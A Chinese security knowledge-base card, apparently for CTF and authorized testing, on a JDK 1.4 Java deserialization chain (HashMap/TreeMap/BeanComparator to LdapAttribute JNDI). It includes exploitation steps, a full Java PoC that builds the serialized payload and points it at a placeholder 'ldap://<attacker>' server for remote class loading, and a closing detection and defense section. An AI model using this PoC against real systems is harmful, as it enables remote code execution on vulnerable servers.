---
id: web-java-deser-jdk14-hashmap-treemap-beancomparator-ldapattribute-jndi
title: JDK 1.4 无 PriorityQueue/TemplatesImpl 的 CB1 变体：HashMap→TreeMap.equals→BeanComparator 触发 LdapAttribute.getAttributeDefinition LDAP JNDI（old system）
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jdk14-hashmap-treemap-beancomparator-ldapattribute-getter-jndi
tags:
- java
- deserialization
- gadget
- commons-beanutils
- beancomparator
- hashmap
- treemap
- ldapattribute
- jndi
- ldap
- ctf
- jdk14
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V948
  verified_at: '2026-11-18T03:52:46+08:00'
  notes: 已对照原文核对；文章无图片（img 目录为空）。链结构 HashMap.readObject→putForCreate→AbstractMap.equals→TreeMap.get/getEntry→BeanComparator.compare 与原文一致；出口 LdapAttribute.getAttributeDefinition→getBaseCtx().getSchema(rdn)→LdapCtx.c_lookup 及调用栈与原文一致；baseCtxURL/rdn 反射构造、不提前调 getBaseCtx、table 替换 key（去 final）等 PoC 细节与原文一致。dedup_review 成立：与既有 LdapAttribute sink 卡（Spring1 代理入口/JDK8）仅共享 sink，入口、触发、PoC、环境均不同；与 CB1 原卡（PriorityQueue+TemplatesImpl）及 OracleCachedRowSet 卡（PriorityQueue+getConnection）入口/出口不同。原文未给受影响版本（JDK1.4 为目标环境），未设 affected_versions。未实机复现
url: /docs/web/java/deserialization/jndi/web-java-deser-jdk14-hashmap-treemap-beancomparator-ldapattribute-jndi/
draft: false
kb_aliases:
- old system
- JDK1.4 CommonsBeanutils 链
- HashMap putForCreate equals 触发 gadget
- TreeMap BeanComparator 入口
- LdapAttribute getAttributeDefinition JNDI
- CB1 JDK1.4 变体
- getter gadget JNDI
---

## 一句话结论

在 JDK 1.4 这类既没有 `PriorityQueue` 也没有 `TemplatesImpl` 的环境里，经典 CB1 链的入口与出口都失效；只要 classpath 有 commons-beanutils，可用 `HashMap.readObject` → `putForCreate` 的 key 比较触发 `TreeMap`（继承 `AbstractMap`）的 `equals` → `TreeMap.get` → `BeanComparator.compare` 调用任意 getter，再把 getter 换成 `com.sun.jndi.ldap.LdapAttribute.getAttributeDefinition`，经 `LdapCtx.c_lookup` 发起 LDAP 请求，由恶意 LDAP 服务返回 Reference 完成远程类加载 RCE（old system 的解法）。

## 原理

- **原链两头缺失**：CB1 依赖 `PriorityQueue.readObject` 触发比较、`TemplatesImpl.getOutputProperties` 作为 RCE 出口。JDK 1.4 没有 `PriorityQueue`（Java 5 引入），也没有内部 Xalan 的 `TemplatesImpl`（JDK 7+ 才有），但 `BeanComparator.compare` → `PropertyUtils.getProperty` → 任意 getter 的调用能力仍然存在，可拆出来单独使用。
- **入口重建（HashMap/TreeMap）**：`HashMap.readObject` 反序列化每个 k-v 时调用 `putForCreate`，按 key 的 hash 找到桶后与已有 entry 比较：hash 相同且 `var1.equals(var6)` 成立（var1 为当前反序列化的 key）就更新 value。把 HashMap 的两个 key 都做成 `TreeMap`（`TreeMap` 继承 `AbstractMap`，其 `equals` 即 `AbstractMap.equals`），反序列化第二个 key 时就会触发 `AbstractMap.equals` → 对每个 entry 调用另一个 map 的 `get(key)` → `TreeMap.get` → `getEntry` → comparator 的 `compare`。
- **comparator 即 getter 调用器**：两个 TreeMap 都用同一个 `BeanComparator("attributeDefinition")` 构造；`compare(keyObj, ...)` 时 `PropertyUtils.getProperty(keyObj, "attributeDefinition")` 反射调用 keyObj 的 getter。key 之一放入 `LdapAttribute` 实例即可命中 sink。
- **出口（getter 换 JNDI）**：`com.sun.jndi.ldap.LdapAttribute.getAttributeDefinition()` 调用 `getBaseCtx().getSchema(rdn)`，沿 InitialDirContext → PartialCompositeDirContext → ComponentDirContext → `LdapCtx.c_lookup` 向 `baseCtxURL` 发起 LDAP 请求并解析返回对象（Reference）；低版本 JDK 可远程加载工厂类。注意：真正的注入点不在 `lookup("AttributeDefinition/" + id)`（那里只能查已 bind 的对象），而在 `getSchema` 触发的 `c_lookup`。
- **为什么能序列化**：`LdapAttribute` 继承 `BasicAttribute`、可序列化；反射设置 `baseCtxURL`（恶意 LDAP 地址）与 `rdn`（CompositeName）即可。文章强调构造时不要提前调用 `getBaseCtx`，否则序列化时 `baseCtx` 字段类型转换失败。
- **构造坑**：直接 `hm.put(tm1,...)`、`hm.put(tm2,...)` 时 HashMap 认为两个 TreeMap key 相等，最终只剩一个 k-v；需要反射取得 HashMap 的 `table`，找到 tm1 所在 Entry，去掉 `key` 字段的 final 后替换为 `tm2.clone()`，使序列化流中保留两个相等 key，从而在 readObject 时进入比较分支。

## 触发条件

- 目标为 JDK 1.4 一类老环境（无 `PriorityQueue`/`TemplatesImpl`），classpath 含可序列化的 commons-beanutils `BeanComparator`。
- 存在接受 `HashMap` 的 Java 原生反序列化入口，未过滤 `HashMap`/`TreeMap`/`BeanComparator`/`LdapAttribute`。
- 目标可出站访问攻击者 LDAP 服务；JDK 允许远程 codebase（1.4 默认 `trustURLCodebase=true`），或配合本地工厂类绕过。
- 攻击者能部署返回恶意 Reference 的 LDAP 服务。
- 仅限授权测试与 CTF 场景。

## 利用步骤

1. 反射实例化 `com.sun.jndi.ldap.LdapAttribute`（`String` 构造器），设 `baseCtxURL = "ldap://<attacker>"`、`rdn = CompositeName("a","b")`；不要提前调用 `getBaseCtx`。
2. 创建 `BeanComparator bc = new BeanComparator("attributeDefinition")`。
3. 建两个以 bc 为比较器的 TreeMap：一个放普通键值，另一个以 `LdapAttribute` 实例为 key。
4. `hm.put(tm1,"111")`、`hm.put(tm2,"222")` 后，通过反射修改 HashMap 的 `table`：把 tm1 对应 Entry 的 `key` 替换为 `tm2.clone()`（需去掉 final 修饰符）。
5. 序列化 `hm`，发送到目标反序列化入口；readObject 时触发 `putForCreate` → `AbstractMap.equals` → `TreeMap.get` → `BeanComparator.compare` → `LdapAttribute.getAttributeDefinition` → LDAP lookup → 远程类加载执行。

## PoC

文章给出的核心构造（占位符替换 LDAP 地址，省略 import）：

```java
// 1) 构造 LdapAttribute sink（反射设置内部字段）
Class<?> clazz = Class.forName("com.sun.jndi.ldap.LdapAttribute");
Constructor<?> cons = clazz.getDeclaredConstructor(String.class);
cons.setAccessible(true);
BasicAttribute la = (BasicAttribute) cons.newInstance("exp");
Field baseCtxURL = clazz.getDeclaredField("baseCtxURL");
baseCtxURL.setAccessible(true);
baseCtxURL.set(la, "ldap://<attacker>");
CompositeName cn = new CompositeName();
cn.add("a");
cn.add("b");
Field rdn = clazz.getDeclaredField("rdn");
rdn.setAccessible(true);
rdn.set(la, cn);

// 2) 两个 TreeMap 共用 BeanComparator，其中一个 key 放 LdapAttribute
BeanComparator bc = new BeanComparator("attributeDefinition");
TreeMap tm1 = new TreeMap(bc);
TreeMap tm2 = new TreeMap(bc);
tm1.put("aaa", "AAA");
tm2.put(la, "BBB");

// 3) HashMap 只保留一个 entry，需反射把已有 entry 的 key 替换成 tm2
HashMap hm = new HashMap();
hm.put(tm1, "111");
hm.put(tm2, "222");

Field tableField = hm.getClass().getDeclaredField("table");
tableField.setAccessible(true);
Map.Entry[] table = (Map.Entry[]) tableField.get(hm);
Method hashM = hm.getClass().getDeclaredMethod("hash", Object.class);
hashM.setAccessible(true);
Method indexForM = hm.getClass().getDeclaredMethod("indexFor", int.class, int.class);
indexForM.setAccessible(true);
int idx = (Integer) indexForM.invoke(hm, (Integer) hashM.invoke(hm, tm1), table.length);
Map.Entry entry = table[idx];

Class<?> entryClazz = Class.forName("java.util.HashMap$Entry");
Field keyField = entryClazz.getDeclaredField("key");
keyField.setAccessible(true);
Field modifiers = Field.class.getDeclaredField("modifiers");
modifiers.setAccessible(true);
modifiers.setInt(keyField, keyField.getModifiers() & ~Modifier.FINAL);
keyField.set(entry, tm2.clone());

// 4) 序列化并本地回读验证（真实利用把字节流发给目标）
ByteArrayOutputStream baos = new ByteArrayOutputStream();
new ObjectOutputStream(baos).writeObject(hm);
new ObjectInputStream(new ByteArrayInputStream(baos.toByteArray())).readObject();
```

文章未给出恶意 LDAP 服务端代码；本地回读时 sink 会尝试连接 `ldap://<attacker>`，需自备 LDAP 服务返回 Reference。原文在 JDK 1.4 环境完成整条链。

## 变体与关联

- **入口变体**：HashMap key 比较也可换成 `HashSet`（ROME EqualsBean 链即走 `HashSet`→`AbstractMap.equals`），或 Kryo 等序列化框架的 Map 反序列化触发。
- **sink 变体**：`BeanComparator` 的 property 可指向其他危险 getter；同类 BeanComparator→JNDI 出口见 [[web-java-deser-beancomparator-oraclecachedrowset-getconnection-jndi]]（OracleCachedRowSet#getConnection）。
- **关联**：`LdapAttribute.getAttributeDefinition` 作为接口方法 sink 的代理链用法见 [[web-java-deser-jndi-ldapattribute-getattributedefinition-sink]]（Spring1 代理入口，JDK 8）；CB1 原链见 [[web-java-deser-commonsbeanutils-cb1-beancomparator-priorityqueue]]；`AbstractMap.equals` 触发 getter 的 ROME 版本见 [[web-java-deser-rome-equalsbean-beanequals-hashset-templatesimpl]]。

## 检测与防御

- **反序列化过滤器**：JEP 290 黑名单加入 `BeanComparator`、`TreeMap`/`HashMap` 中比较器异常组合、`com.sun.jndi.ldap.LdapAttribute`；白名单场景直接拒绝非业务类。
- **JDK 升级**：高版本 JDK 默认关闭远程 codebase；但 lookup 外连仍会发生，需网络层封堵。
- **网络侧**：监控反序列化调用栈发起的 LDAP/RMI 出站连接（尤其 readObject → JNDI 的进程行为）。
- **依赖**：commons-beanutils `BeanComparator` 不应用于处理不可信序列化数据；消除不可信 Java 原生反序列化入口。
